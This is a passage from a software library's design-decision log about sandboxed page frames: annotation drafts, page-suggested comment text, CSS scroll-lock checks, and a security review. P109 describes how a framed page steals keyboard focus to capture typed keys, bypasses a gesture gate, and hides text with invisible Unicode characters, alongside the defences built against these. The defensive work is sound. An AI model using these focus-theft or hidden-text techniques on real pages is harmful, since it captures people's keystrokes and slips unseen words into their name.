div` (in the rule, the fix and the style attribute's fix; the message 346 characters, 3,128
before), one of 59 as `#id`; a layer 100,000 deep not read (it overflowed the stack), 16 deep read;
80,000 declarations of body and an `@layer` of 80,000 names timed against sixteen times 5,000
(under eight times as long, and each under 2 s: about 0.06 s and 0.14 s here, 36.6 s and 36.3 s
before); after the third review: html, body, the root and 24 paragraphs with 4,000 classes each
against two 2 MB `.a.a….b` rules, timed against sixteen sixteenths of both (under eight times,
under 2 s: 0.1 s here, 178 s before; a sixteenth of both took 0.74 s, a quarter 11 s), a
compound of 32 classes read and 33 not, a deep layer's parents declared where it comes (`theme`
before `reset`), `!important` within the 60 characters, a custom element as `body > *`, the root
by its own `style="overflow: auto"` and Tailwind class held without a height and not with
`h-full`, by `block-size`, `max-block-size` and `calc(100vh - 56px)`, and a `style="overflow:
auto"` below the root still a scroll box; after the fourth review: the four app shells (a
Tailwind flex column with a `flex-1 overflow-y-auto` root, `display: flex` with an inline-styled
root, Tailwind's grid with an `overflow-auto` main, an `h-[calc(100vh-4rem)]` root) and `min()`,
a longer `calc()` and a length silent, the content's heights (none, `fit-content`, `auto`, a
`display: block` body, 100% of a content-tall body) held; `calc()` read only as a whole less one
positive length (`- 1px + 2000px`, `- -2000px`, `-10px`, `var()` not), `calc(100% - 4rem)` one
screen under a one-screen body and not under a content-tall one; an `@import` into a layer 17
deep declaring its first 16 parts; with no root, a body child's `style=""` still a scroll box;
the fix `!important` where `#root` or `body > div` stands for a more specific selector, not where
it is the selector; after the fifth review: `:root { overflow: hidden }` and `* { height: 100%;
overflow: hidden }` held (the fix under their own selectors), `#\72 oot` as specific as `#root`
so no `!important`, a flex column under a body that grows with the page held, and a root of
`640px` under such a body too; a layer opened early with nothing for the page losing to a later one, a sub-layer below
its parent's own rules either way round. `test/files.test.ts`: a linked sheet (its
path and line), an `@import`ed one, each page by what it links, overrides across sheets in either
order, print, alternate and missing sheets, and `admitFiles`'s note; ten sheets each importing the
next six times (11 asks, well under 2 s; without the budget it ran past 60 s), a thousand links to
one sheet (asked once), and a hold past 32 sheets unread; `lintFiles` on a page linking a 1.8 MB
sheet of 230,000 declarations for body, under 3 s (0.2 s; 285 s before); 999 pages sharing a 1
MB sheet (a version's most files) the entry and 7 more checked, in that order, and "991 pages
not checked" said, under 10 s (41 s before) and under four times what 8 pages cost; eight
pages or fewer, no note; eight pages, the first five linking a sheet just under 2 MiB, four
checked and the fifth stopping the rest, the three cheap ones after it too ("4 pages not
checked"); a page's own `<style>` charged (three of 3.5 MiB, the third not checked, nor a cheap
one after); four pages each spending a page's million match steps, two checked; in a child
process under a 48 MB heap, one page linking a 2 MiB sheet of each of six shapes: `.kN{top:0}`,
`div{top:0}`, one rule's 300,000 selectors, anonymous layers, layers 15 parts deep and named
layers of six declarations (each runs in 32 MB; the fourth review's code ran out at 128 MB on the
first three, 8daa075 on the third; 11c422f on the last three at 64 MB, the layers 15 parts
deep at 128 MB too), and 500
pages of 192 KB as bytes (8 checked, "492 pages not checked"; 11c422f ran out at 96 MB). After
the sixth review: 1,023 layers and a new one read, 1,024 and a new one not, `a.b` with one place
left not, an unlayered rule and a layer already named still read, an `@import … layer(z)` past
them not read; a layer's name of 256 characters read and of 257 not, nor one of 250 with a
sub-layer of 6; an `@import … layer()` of 256 characters read and of 257 not; a statement's
257-character name taking no place among the 1,024; a 1.9 MB layer name with 5,500 anonymous layers in it, under the 48 MB heap and
5 s (out of memory at 1,024 MB before); a page's own `<style>` past
4 MiB not read and the next one read; Tailwind's `h-[calc(100vh-4rem)] overflow-hidden` on the
root held, `h-[calc(100vh--4rem)]` not one screen. The manual's examples and the
Vite + React fixture still lint clean.

**Revisit when** `checkPage` measures scrolling in a browser (then this can defer to it), a host's
viewer scrolls the frame itself (a page then can't be held), or the misses above show up in
published pages.

## P107 · 2026-10-23 · Draft marks: a person's unposted comments, a dashed line and a hollow marker with no number · Accepted

A host adding batch comments (Raft Artifacts) shows a person's unsubmitted comments, drafts, in the
page while they write more: at their anchors, in a style apart from posted comments, so that what
others can already read and what only the author has written so far don't look alike. P104's marks
have one look (a solid underline, a filled numbered marker, or neither), and P104 rejected a style
knob per mark for want of a need. This is the need: one state, not a knob.

**Decision.**
1. **`AnnotationMark.kind?: "posted" | "draft"`**, absent meaning posted. `checkMarks` checks it
   as it checks the other fields: any other value (a typo, another case, a number, null) throws,
   naming the mark. A posted mark is sent to the frame as 0.10.0 sent it (no `kind`, whether the host
   said `"posted"` or nothing), so nothing changes for a host that has no drafts, nor for the page.
2. **A draft has a marker, never a number.** Its `count` is still checked (a bad one throws: it is
   the host's bug) and then dropped: the frame gets `{ id, anchor, kind: "draft" }`. The shell, too,
   draws no number for a draft and drops a mark of a kind it doesn't know. A draft gets a marker
   with or without a count (`hasMarker`), so everything P104 and P105 give a mark with a marker it
   gets the same way: `activated` taken for its id (within a gesture), `anchored` with the rest,
   following after a scroll or a change of the content (a host whose only markers are drafts is
   followed), placement in the gutter, compact where it must, stepping aside while picking.
3. **Drawn apart.** A draft's text mark is a dashed 2 px underline (3 px when active) over a
   lighter fill than a posted mark's; an element's is P104's quiet outline, dashed. Its marker is
   hollow: a near-white bubble with a 1 px dashed amber edge and the bubble glyph's outline
   (stroked, not filled), no number, the same size as a posted marker without one (so placement is
   unchanged). Hover and active lighten it, as they do a posted one. The colors are the layer's own,
   as P104's are (the page's styles don't reach the layer), and read on light and dark pages. No
   new motion (the focus flash is the posted mark's). The shell has no forced-colors or
   high-contrast styles of its own; in forced colors a draft's dashed borders survive where the
   posted marks' box-shadow underline doesn't, which is the shell's gap, not this change's.

**Trust.** Unchanged in kind from P104; one thing more the page learns.
- *What content can now learn:* which of its marks are drafts, that the person viewing it is
  writing a comment there before they post it. Accepted, and said in THREAT_MODEL §7: the host sends
  drafts only to their author's own frame (Porthole can't tell whose a frame is: it is the host's
  duty, said in ADOPTING.md); the page is the thing being commented on and already sees where that
  person selects (`selected`) and points; and closed egress keeps what it learns off the network.
  Not off the channels the host opens: with the runtime's `db` writes and `user`, a page can read
  who is viewing (`user.get()`) and which shown marks are drafts, and store "viewer A is drafting
  at section 3" where its author and other viewers read it before A posts, then tie A's posted
  comment to A by its anchor and time; origins a config declares for egress (an MCP App's
  `connectDomains`, an `egress` the host opened; the `liveWidget` preset has none, P103) carry it
  out the same way (THREAT_MODEL S4, S5, §7). So a draft's existence, place and timing are the page's to
  pass on wherever the host gave it a way, and ADOPTING.md says: don't send drafts to such a page,
  or accept that its author and other viewers can learn of them. Nothing else of a draft reaches
  it: not its count (dropped, control `draft-count`; a host that sends a mark per draft tells how
  many there are), and its id is the host's, which ADOPTING.md already asks to say nothing.
- *What content can fake:* `activated` for a draft's id, as for any mark with a marker (P104,
  P105): the host's view of a draft opens on it, guarded as THREAT_MODEL §6 says, and never acts
  (no submit, no discard one click away).
- *A shared frame:* a host that sends drafts into a frame several people see tells that page, and
  whatever it draws for them, what one of them hasn't posted. That is the host's choice to not make.

**API.** `AnnotationMark.kind`, `AnnotationMarkKind` (exported), `hasMarker` (internal to the host
and its checks). `annotations.show` throws on a bad `kind` (React's `annotations` reports it
through `onHostError`, kind `"annotations"`). No other change: posted marks, every report, the
bridge's rate are as they were. The shell is the content server's: one from before P107, given a
draft by a newer host, draws it as a posted mark without a marker (it ignores `kind` and has no
count), so a host upgrades its content server's Porthole before sending drafts.

**Tested.** `test/annotate.test.ts`: `checkMarks` keeps a draft's kind and drops its count, sends
`"posted"` as nothing, still refuses a draft's bad count, and throws on `"Draft"`, `"note"`, `""`,
`"draft "`, 1, null, true and `{}`; on `createHost` over a stand-in platform, `activated` taken for a
draft with and without a count, and dropped for a posted mark without one. `leak/annotate.spec.ts`,
on Chromium, WebKit and Firefox: the same anchors as posted marks (count 0, so neither has a number)
and then as drafts look different in the frame and on the words; on Chromium, every draft's marker
and line carry the draft's style and the markers have no number though one draft was given 7; a
draft and a posted mark together, each drawn its way, the draft's text and element markers' clicks
and the posted one's reported for their ids, none reaching the content's listeners (control
`marker-click`, the shell's stop out, fails it too); the page,
listening to its own window, reads a draft as `{ id, anchor, kind }` and posted marks as before
(control `draft-count`, the count left on drafts, fails exactly that test); a raw `show` posted to
the frame from the host's page, past `checkMarks`, with a draft given a count and a mark of kind
`"note"`: the draft's marker is a bubble without a number (by its clicked box on every engine, by
its words on Chromium) and the unknown kind is neither anchored nor drawn (control
`draft-shell-checks`, the shell's two checks out, fails exactly that test); drafts alone followed
once a scroll settles. P104's and P105's marker tests and controls pass as before.

**Threat it re-opens.** None of Porthole's: no default, gate or policy loosens. The page learns one
fact more (a mark is a draft), bounded by the host's duty above.

**Rejected.**
- A style per mark (colors, dashes) for the host to choose: P104's reason; two states cover the
  need, and a style the host picks is one more thing the page reads.
- Hiding that a mark is a draft from the page (drawing drafts the host's own way, over the frame):
  the host can't place over the frame what moves with the frame's scroll without the frame's
  reports, which is what markers are; and the author's own frame is the one place a draft goes.
- A draft's count drawn as a number: a hollow marker with a number reads as posted; a host with
  several drafts at an anchor gives them one mark or several, as it likes.
- A dot without the glyph: the bubble's outline reads as "a comment, not yet", and keeps the size,
  so a draft's marker sits where a posted one would.

**Revisit when** a host needs drafts in a frame others see (then the host draws them itself), a
third state is asked for (resolved, private: then a state list, still not a style knob), the
shell gets forced-colors styles, or MCP Apps defines annotations.

## P108 · 2026-10-26 · A comment's draft from the page: text the composer starts with, never posted by the page · Accepted; amended by P109

Amends P090. A page that asks for decisions (Raft's "decision sheet": a card per question with
"Approve" and "Needs changes" buttons) opens the host's composer at the card with `comments.open`
(P090), and the person then types the same words every time. xxchan asked for the button to carry
them (#proj-workspace, 2026-10-26).

**Decision.**
1. **`comments.open(anchor, { draft })`.** `draft` is text the composer starts with: a string, not
   blank, at most 2,000 characters (the quote's limit), well-formed, and nothing a person can't see
   (P100's `unseen`: no zero-width, bidi or tag characters, no controls but a new line and a tab,
   so a checklist is fine). Anything else refuses the call as `invalid` before any handler, as a
   draft that isn't a string does: the shell sends it as the page gave it (options that aren't an
   object send `null`), read after the click's check, so a getter that throws is a rejection. The
   handler gets `{ anchor, draft }`.
2. **The rest is P090's.** From a gesture (`user-activation`, 30 a minute), view level; content
   hears only whether the composer opened; no method reads a thread; the page never posts. (The
   review of 0.12.0, P109: that gate was the host page's activation, which any gesture on it gives
   for 5 s, the person typing in the host's own composer included, not "a click" in the frame;
   P109 asks for the person in the calling frame.)
3. **The host's duties** (THREAT_MODEL §6 and §7, ADOPTING's example): show the draft whole, as the
   person's editable plain text, in its own composer; post it only on the person's Send; arm the
   composer as §6 arms a view the content brought: no press, and no Enter that sends, for 500 ms
   after it opens, Send not focused, beside the frame where the layout allows. Once posted the
   comment is the person's, mentions in it included: that is why they must see it all first.
   (P109 adds: an open never replaces what the person typed; the composer takes no focus, sends
   on no Enter until the person has acted in it, and says the text is the page's.)
   `defineRuntimeConformance` checks that the handler takes a draft (answers a boolean); that it
   never posts on its own can't be seen from a handler and is the host's.

**Why.** The comment is still the person's word: they see all of the text, can change or drop it,
and post it themselves, as P090 requires. What the page saves them is typing.
**Threats it opens, and their bounds.**
- *Words the person didn't read:* a long draft hiding a line they wouldn't sign, or one an agent
  reading the comment later takes as their instruction. Bounded by visible text only (no hidden
  characters: the review found tags, U+200B and U+202E would otherwise pass), 2,000 characters, and
  the host showing it whole; reading it is the person's.
- *Click-through:* before P108 a stray press on Send posted nothing; now the first click already
  loads a postable comment, and the page can place its button where Send will appear (the second
  click of a double click), or ask the person to press Enter. Bounded by the host's arming (above).
**Rejected.** The page posting the comment (P090); a draft without a gesture; rich text or
mentions resolved from the draft before posting (the host would be acting on the content's names);
coercing what isn't text into text (`String(null)` is "null", which the person never meant).
**Tested.** `test/runtime.test.ts` ("a draft (P108)": as given, a checklist too; past 2,000,
blank, a number, null, a lone surrogate, tag characters, U+200B, U+202E, a bell: `invalid`, no
handler); `leak/served/runtime.spec.ts` ("a comment's draft is the host's to check": from real
clicks, a zero-width space, tags, 2,001 characters, a number and a string as options open nothing
and reach no handler, a checklist reaches the composer; "comments are write-only": the draft beside
the anchor). Negative control `comment-draft` (the draft taken as given) → the first case, every
engine. `types/runtime/v1/check.ts` (the page-shaped call compiles); the runtime conformance's
comments case sends a draft.

## P109 · 2026-10-26 · After the review of 0.12.0's drafts: the keyboard given back, `comments.open` from the frame the person is in, a page's draft the person's to act on, stricter draft text · Superseded in part by P149 (the keyboard given back, `comments.open` from the frame the person is in; the draft rules stand)

Amends P090 and P108, and THREAT_MODEL §6 and §7. From the review of P107 and P108 at 0.12.0
(2026-10-26: no P0, two P1s, three P2s, two P3s) and the review of the 0.11.0 and 0.12.0 releases
(three documentation findings). Both P1s are about the person at the keyboard beside the frame,
where P107 and P108 put the person's unposted words (a composer, its drafts) and tell the page when.

- **D0 (P1).** A framed page calls `focus()` on its own input whenever it likes, and on Chromium and
  WebKit needs no gesture for it: the keyboard leaves the host's focused composer, and the rest of
  what the person types goes to the page (measured on all three engines, the take at once, the
  page's input then holding everything after it). True of every display since 0.1, not only of
  drafts; nothing in THREAT_MODEL, ADOPTING or the suite named focus as a channel, and §7's "what
  they wrote stay[s] in the host's own UI" didn't hold.
- **D1 (P1).** The `comments` gate was the host page's transient activation, which lasts 5 s after
  any gesture anywhere on it, typing in the host's own composer included; the shell's click check is
  the page's own and a raw `porthole/call` skips it (on Firefox, where the person typing in the host
  gives the frame activation too, the shell's own call passed). So a page opened the composer with
  its draft every 2 s while the person typed their own comment, never clicked; P108's and §7's "a
  click to open" was wrong, and nothing said what an open does to a composer that holds the
  person's words.
- **D2–D4 (P2).** The host duties let a page-drafted composer take focus (keys typed for the page
  land in it) and send on Enter after 500 ms; P107's "no submit, no discard one click away" in a
  draft's view wasn't in the host docs; nothing asked the composer to say its text came from the
  page, while the page can draw the person's own draft markers.
- **D5, D6 (P3).** The draft's "visible text" kept P100's joiners between shaped letters and in
  emoji (identical pixels on all three engines: about a bit per letter boundary), U+2028/2029
  (drawn as nothing on Firefox and WebKit), and blank-looking text; the anchor's label and quote
  beside the draft weren't checked for any of it.
- **R-1–R-3 (docs).** P108's duty wording (R-1, as D1); 0.11.0 was never published (its release
  stopped at the CI gate) though CHANGELOG and THREAT_MODEL read as if it were, and 0.12.0's notes
  left out 0.11.0's (R-2); THREAT_MODEL §8 and its status line were stale (R-3).

**Measured** (served frames on Porthole's own `createHost`, Chromium 153, Firefox 155, WebKit 26.6
through Playwright 1.63; WebKit with libraries extracted on a box that lacks them):
- What the host's page sees of a move into a frame. Chromium and WebKit blur its window as it
  happens; at that blur a press on the frame (a click, a held press, a tap) leaves the frame element
  `:active`, and a page's own `focus()` doesn't; a Tab is the host's own keydown just before.
  Firefox doesn't blur the host's window and shows no `:active` (false even while a press is
  held); a focusout on the field wasn't seen in these runs (the review of the guard saw one):
  `document.activeElement` changes, read at the next animation frame, and the pointer over the
  frame (`:hover`, `pointerover` on the frame element, for a touch too) is all it shows of a press.
- Transient activation lasts 5.04–5.10 s after a gesture on all three, and Playwright's
  `evaluate` in a frame is a gesture there on all three.
- Focus given back inside that blur (synchronously or in a microtask) leaves Chromium and WebKit
  split: the host's `activeElement` is its text area, the keys still go to the frame (all 47 of a
  sentence). Given back in a task after, it holds; Firefox takes it back only from a frame that was
  blurred first.
- Nothing the host sets on the frame stops its `focus()`: an `inert` frame took focus 60 times in
  2 s on Chromium and Firefox. So focus given back can't stop a page trying again, and each try
  leaves it the keys typed until focus is back.
- With the guard below, a page calling `focus()` every 700 ms, 250 ms, 30 ms or in a busy loop
  while the person types a 47-character sentence 60 ms a key into the host's text area (one run
  each, on a loaded box): the composer kept every key on Chromium and WebKit and all but one in one
  of four runs on Firefox, and the display was stopped after three tries; without it the page got
  every key after its first try. Each try the guard undoes leaves the page the keys typed until
  focus is back, which is why it stops a page that keeps trying (point 1).

**Decision.**
1. **The focus guard** (`src/platform/focus-guard.ts`, in the web platform, so every `createHost`
   display and `PortholeView` has it, on by default with no option). When focus leaves one of the
   host page's text fields (a text area, a text-taking `<input>`, an editable region, inside open
   shadow roots too) for a display's frame, the move is the person's if:
   - the host moved it (`DisplayHandle.focus()`, new: a frame's `iframe.focus()` called by the host
     itself would be taken for the page's);
   - their last key on the page was Tab or Shift+Tab, within a second;
   - a press on the frame: where the engine tells the move as it happens (Chromium, WebKit), the
     frame element is `:active`; where it doesn't (Firefox), the pointer is over the frame and came
     over it after the text field got focus and after the person last typed on the page;
   - or a gesture the host's own events don't explain: the page has transient activation, and for
     longer than activation lasts (5 s) it saw no gesture of its own (a key, a press, a click, text
     typed) and the text field has had focus: the person pressed or activated something in a frame
     since (an assistive technology's activation moves no pointer and sends the host no key).
   Anything else is the page's: once the engine has finished the move, focus goes back to the text
   field (the frame blurred first), and the display hears `focusTaken` (`{ typing }`: a key on the
   page within the last second; React `onFocusTaken`). Three while the person types within 10 s,
   or five within 2 s, stop the display, as a frame that keeps navigating away is (P031): a
   `contentError`, "The content kept taking the keyboard from the page; it was stopped.", and
   `reload()` runs it again. A page that takes focus once on its own (an input it focuses on load)
   gets it taken back once, and isn't stopped.
2. **`comments` asks for the person in the calling frame** (`CapabilitySpec.inFrame`): its
   `user-activation` gate also needs the host page's focus in that frame (`Surface.focused()`),
   after the guard judged any move into it, so keys that reached the frame before focus went back
   count for nothing. A press in the frame or a Tab into it gives that focus (measured: a click on
   a button, on text or in a field puts the host's `activeElement` on the frame, on all three); the
   person typing in the host's UI, or a gesture in another display, doesn't. Refused as
   `no-user-activation`. The other gesture-gated functions keep the page's activation alone:
   `sendPrompt` and `callTool` are confirmed by the person, a copy shows its notice, a link opens a
   tab; none of them writes into the person's words.
3. **A page's draft is the person's to act on** (THREAT_MODEL §7 and ADOPTING, with code): an open
   never replaces, appends to or moves what the person typed or the place they chose (answer
   `false`, or show the page's words as a separate suggestion that takes no focus); a composer the
   page filled takes no focus when it opens and doesn't send on Enter until the person has focused
   or edited it themselves (Send is a click until then); it says the text is the page's ("Suggested
   by this page", drawn by the host outside the frame) until the person edits it, and never shows
   it as one of their own drafts (the host's own list of drafts is how a person finds theirs, not
   the frame's markers, which the page can draw too); and a view a frame's report opens, a draft's
   included, puts nothing one click away that posts, submits, resolves, deletes or discards.
4. **Stricter draft text** (`parseCommentRequest`): a draft is refused for any invisible character
   but a joiner or non-joiner with a letter or mark on each side (U+200C, U+200D: Persian's
   می‌خواهم, Hindi's क्‍ष, Malayalam's എന്‍റെ; in any script, since a person's text needs them
   wherever letters shape) and a variation selector after a pictograph or in a keycap (❤️, 1️⃣):
   so a joiner first or last, doubled, beside a space or punctuation, or in an emoji sequence
   (👩‍💻) is refused, where it shapes nothing and hides text or makes a blank-looking draft; a line or paragraph
   separator (U+2028, U+2029), blank-looking text (only spaces of any kind, blank lines and U+2800),
   more than 32 blanks in a row, or more than two blank lines in a row. The anchor's `label` and
   `quote` lose what a person can't see (P105's `withoutUnseen`, and U+2028/2029) and are refused if
   that leaves them blank: they are shown beside the draft, never posted as the person's words, so
   they are cleaned as P105 cleans an annotation's label rather than refused.
5. **The docs say what holds** (R-1–R-3): THREAT_MODEL §6 (what every host gets and must do about
   the keyboard; no action one click away in a draft's view), §7 (the keyboard, the composer's
   duties, the gate as it is), §8 (the 2026-10-19 review's decisions, all merged) and its status
   line; CHANGELOG marks 0.11.0 as never published, its changes shipped in 0.12.0, and carries its
   upgrade notes into the next version's; capabilities.ts says what `user-activation` is.

**Trust.** What holds, and what doesn't:
- A page can still take the keyboard; what it gets is the keys typed until focus is back (none to
  one in a sentence, measured), and a page that keeps trying is stopped. On Firefox, which tells
  the host's page nothing of the move or of a press in the frame, the guard reads focus at each
  animation frame, so the keys typed in that frame go to the page; and a page can keep the
  keyboard while the pointer rests over its frame if it came over the frame after the person last
  typed on the page and after the text field got focus (a person who typed, moved the pointer over
  the frame, and types on without clicking). Accepted, and said in THREAT_MODEL §7.
- A false take-back: a press on the frame on Firefox while the pointer has rested over it since
  before the text field got focus (a composer that opened on a selection in the frame), and an
  assistive technology's activation within 5 s of the person's own key or press on the page, are
  taken for the page's, and focus goes back to the text field; the next press once the pointer has
  left the frame and come back, a Tab, or an activation after those 5 s, is the person's. Firefox also
  focuses a frame's document but not its field on a press that follows typing in the host, with or
  without the guard (measured).
- Moves between two frames, or into a frame from what isn't a text field, aren't judged: no text
  of the host's page goes with them (S7 covers a frame beside another).
- A host with its own platform (a native web view) has no guard unless it implements `focused`,
  `onFocusTaken` and `focus` the same way; without `focused`, `comments` keeps the activation gate
  alone, as before.

**API.** `DisplayEvents.focusTaken` (`{ typing: boolean }`), `DisplayControls.focus()`,
`PortholeFrameProps.onFocusTaken`; `Surface.focused?`, `onFocusTaken?`, `focus?` (the platform
seam); `BridgeOptions.focused`; `CapabilitySpec.inFrame`. A draft or an anchor refused before is
refused still; some accepted before are refused now (joiners, separators, blank runs), and a label
or quote with invisible characters reaches the handler without them.

**Tested.** `test/focus-guard.test.ts`: `personMoved` per rule, per engine kind, the composer
opened on a selection and the Tab window. `test/runtime.test.ts` (D5, D6): the review's payloads
refused (a family emoji, a joiner first, last, doubled, beside a space or punctuation, U+2028,
U+2029, a draft of U+2800, 1,900 no-break spaces, four blank lines), Persian, Hindi, Bengali and
Malayalam with their joiners, ❤️, 1️⃣, 👍🏽 and a checklist pass; a label with a
right-to-left override and tags, and a quote with a zero-width space, reach the handler without
them, and one with nothing visible left is refused. `leak/served/runtime.spec.ts`, Chromium,
WebKit and Firefox: "a page that takes the keyboard while the person types in the host's
composer gets a key or two at most, and is stopped" (the pointer resting over the frame, the
composer focused by the host as on `selected`, the page's `focus()` every 500 ms); "the person's
own moves into the frame keep the keyboard" (a press on its field after typing in the composer, a
Tab, an activation in the frame with no host event 5.5 s after the composer's last gesture);
"comments.open while the person types in the host's composer reaches no handler, by the page's own
call or the shell's; from a press in the frame it does"; "a page that takes the keyboard back on
its own blur keeps none of it" (GK-1, below). Negative controls `focus-guard` (every move taken for
the person's) → its two probes, and `comments-in-frame` (the focus check out) → its probe, every
engine; `focus-guard-watch` (the watch after a take-back out) → the blur probe on Firefox.

A joiner between two letters that shapes nothing draws as nothing (the review's Devanagari and
Arabic payloads, about a bit per letter boundary): accepted, as P100 accepts it, because refusing
it refuses Persian and the Indic scripts' ordinary text (the coordinator's call after the first
cut refused all joiners). A Malayalam word that ends in an old-style chillu (a virama and U+200D
before a space) is refused; the atomic chillus (U+0D7A–U+0D7F) pass.

**Threat it re-opens.** None: no default, gate or policy loosens. A draft, a label or a quote
refused before is refused still.

**Rejected.**
- Making the frame `inert` while the person types (or after a take-back): it doesn't stop a
  cross-origin frame's `focus()` (measured), and it hides the frame from assistive technology.
- Giving focus back inside the blur: Chromium and WebKit then show the text area focused while
  the keys go to the frame (measured), worse than no guard, since the host believes it.
- The pointer over the frame as a press on every engine: the composer that opens on a selection
  has the pointer resting there, which is the case D0 is about; on Chromium and WebKit `:active`
  says more, and only Firefox, which says nothing else, falls back to it.
- The focus check on every gesture gate: the others don't write into the person's words (above),
  and pages that call them from a gesture the host's page had (Playwright's evaluate in tests, a
  host button that forwards a click) would change behavior for no closed threat.
- Refusing every joiner in a draft (the first cut): it refused Persian and the Indic scripts'
  ordinary text; P100's list of shaping scripts instead: any letters may need them, and the
  hiding needs a place where nothing shapes (a space, punctuation, an edge, a run), which is
  refused. Stripping rather than refusing: a draft is the page's words in the person's name,
  which Porthole refuses rather than rewrites (P100); a label and a quote are shown, never
  posted, so they are cleaned (P105).

**After the review of the guard** (2026-10-26, GK-1, P1 on Firefox; Chromium and WebKit held
against every strategy tried). A page that only takes focus back on its own blur
(`field.onblur = () => field.focus()`, no timer, no gesture) beat the guard on Firefox: 38 of 38
keys of a sentence reached the frame, `focusTaken` fired once, the display was never stopped, and
`comments.open` reached the handler 10 to 13 times. The take-back's `frame.blur()` fires the page's
blur, whose `focus()` left Firefox's focus on `<body>`; the next look then took `<body>` for where
focus was and stopped looking (it looked only while a text field had focus); and the person's keys
went to the frame, so the page saw no typing to count. Now:
- **The guard keeps watching after each take-back** (each animation frame, `HELD_MS` 300 ms): focus
  found in the frame again, or on nothing, is a take-back that failed (after `GIVE_BACK_MS`, 100 ms,
  for one that hasn't landed yet; at once for one taken again after it landed), given back again
  and counted as `failed`; the watch ends once focus has stayed in the field, the person presses
  the host's page or puts focus somewhere of theirs, or the frame presses through as the person's.
  A move into a text field from a frame is watched the same way, and focus going from a frame to
  nothing just after the person pressed a text field is taken back to it (on Firefox, a page with a
  gesture of the person's that fights back leaves focus there; the keys would be lost).
- **The guard looks at each animation frame while any frame is guarded**, not only while a text
  field has focus, so it knows where focus is when it next moves (one read of the focused element a
  frame), and looks at once after a focusout.
- **The stop counts a failed take-back like one made while the person typed**: three of either
  within 10 s, or five within 2 s. A person's own move never fails a take-back.
- **`focused()` asks for the person's own move into the frame**: a frame that took focus when
  nothing of the host's had it (no press, Tab or unexplained gesture) holds it, but isn't the
  person's for a gesture gate; and it is false for 1 s after a press on the host's page that came
  after focus went into the frame (the press gives the page activation before focus leaves it).
- **`focusField(field)`** (new export): the host's own move into one of its text fields, for a
  composer that opens focused. Firefox ignores a host's plain `focus()` while a frame that has a
  gesture of the person's (the selection that opened the composer) holds focus and takes it back on
  its blur: no focus event, the keys go to the frame (measured; Chromium and WebKit move it).
  `focusField` blurs the frame first and has the guard watch that focus lands, a frame that keeps it
  failing take-backs toward its stop. A host that opens a composer with a plain `focus()` beside
  such a page on Firefox isn't covered (THREAT_MODEL §7).
Measured, the review's probe (`blurOnly`, `blurPlusInterval`, `focusoutOnly`; the person types a
38-character sentence 70 ms a key): Firefox before, 38 of 38 keys to the frame, never stopped, 10
opens; after, at most 1 key to the frame, four `focusTaken`, stopped, no open; Chromium and WebKit
0 keys, no open, before and after. A page that fights with a gesture of the person's, the person
clicking the composer: Firefox before, every key lost to `<body>` and nothing counted; after, 1 key
to the frame, stopped. The host opening its composer with `focusField` beside such a page after the
person's selection in it: Firefox, all but one key in the composer, stopped after three failed
take-backs; with a plain `focus()`, every key to the frame. The new probes and the honest ones
passed three times in a row on all three engines. Rejected: a one-off check of the give-back, or a
focusout listener alone (the review tried both: the page's re-take races any single check).

CI's slower Firefox then failed the blur probe twice ("got ''"). Reproduced on two cores, four
workers, 20 runs: 2 failed. The trace: the page's own `focus()` came late (its timer, under load)
and met the person's press on the composer; Firefox left focus on `<body>` (not the frame, not the
composer), no move the guard judged, so every key was lost to `<body>`, none reached the frame,
and nothing was counted. Now a press on a text field that leaves focus on nothing within 300 ms is
taken into that field (a take-back the page failed if a frame had focus as the person pressed),
and a display stopped mid-fight gives the field focus back if Firefox leaves it on nothing as the
frame goes. The probes wait for states (the page armed once its own activation lapsed, the frame
holding focus, the fight over) instead of times.

**Revisit when** an engine stops blurring the host's window on a move into a frame, or shows a
press on the frame without `:active`, or Firefox starts doing either (the guard then judges every
engine alike); browsers give the embedder a way to stop a frame's `focus()` (Permissions Policy's
`focus-without-user-activation`, Chromium-only and experimental today); a host needs drafts in a
script whose joiners shape; or MCP Apps defines focus between a host and a view.

## P110 · 2026-10-26 · After the audit of P106: the scroll-lock rule fails soft, reads only the sheets it may, and sees a fixed body · Accepted

Amends P106. The audit of 0.12.0 (2026-10-26, part "scroll") found no isolation surface in P106
(text in, a string out, on the host's side) and five findings about what a page's text does to the
call, and what it misses.

**Decision.**
1. **A CSS escape is read as CSS Syntax reads it** (S1). An escape of 0, a surrogate or past
   U+10FFFF (six hex digits reach U+FFFFFF) is U+FFFD. `String.fromCodePoint` threw on the last:
   one selector like `.\ffffff`, in a page, a linked sheet or a page past the entry, threw out of
   `lintContent`, `admitContent`, `lintFiles`, `admitFiles` and `checkPage`, and so failed the
   show or publish of a page browsers accept (0.10.0 had no such path).
2. **The rule fails soft.** It is advisory, so a throw inside it is that page not checked, never
   a failed lint: `scrollLock` catches it and says "The page wasn't checked for scroll lock: its
   styles couldn't be read. If it holds html, body or its root to one screen (…), let it scroll
   as a document.", a warning with the page's path and no line. The other pages of a version are
   still checked.
3. **Only the sheets the rule may read are asked for and decoded** (S2). A linked sheet is found
   with the fewest characters it may hold first (`LinkedSheet` gives `{ path, least, text() }`:
   a string's length; as bytes, a third of them less a BOM's, as UTF-8 takes at most 3 bytes a
   character), so `take` refuses one whose fewest characters are already past what's left (32
   sheets, a page's 4 MiB, the version's 8 MiB) before its text is decoded; once a page has read
   32 sheets or 4 MiB, or the version's budget is spent, no sheet more is asked for. Otherwise it
   is decoded (as bytes, at most the 6 MiB that hold its first 2 MiB of characters), cut to 2 MiB
   of characters, and charged what it holds, or dropped if that doesn't fit. The caps count
   characters, as they did, whether the host gives strings or bytes: the first cut of this
   charged and cut a sheet given as bytes by its bytes, and the re-review showed that reads less
   in a way that also warns wrongly (an override past 2 MiB of a non-ASCII sheet's bytes, or in a
   sheet past the page's 4 MiB of them, went unread, and the hold before it was warned; as
   strings, the same version was silent). `lintFiles` keeps no decoded sheet past its read (it
   kept every one for the set).
   Measured with the audit's shape (one page linking 400 sheets of 240 KB, each with one CJK
   character, as bytes, 96 MB; node 24, arm64): before, out of memory under a 64 MB heap, and with
   2 GB 209 MB of heap in use after the call, 445 MB peak RSS, 922 decodes of 198 M characters;
   after, it runs under a 32 MB heap, 28 MB in use after the call under 64 MB, 259-269 MB peak
   RSS (220-237 MB with the page linking none), 539 decodes of 104 M characters (522 and 100 M linking
   none: the rest is the 17 sheets that fit 4 MiB).
4. **A fixed body holds the page whatever its height** (S3), and **body's own overflow is the
   viewport's where html's is visible**. A fixed box adds nothing to what the frame scrolls, so
   `body { position: fixed; top: 0; left: 0; right: 0 }` (the scroll-lock libraries' way, as
   static CSS) holds it, as does `body { position: fixed; inset: 0; overflow: auto }` with html's
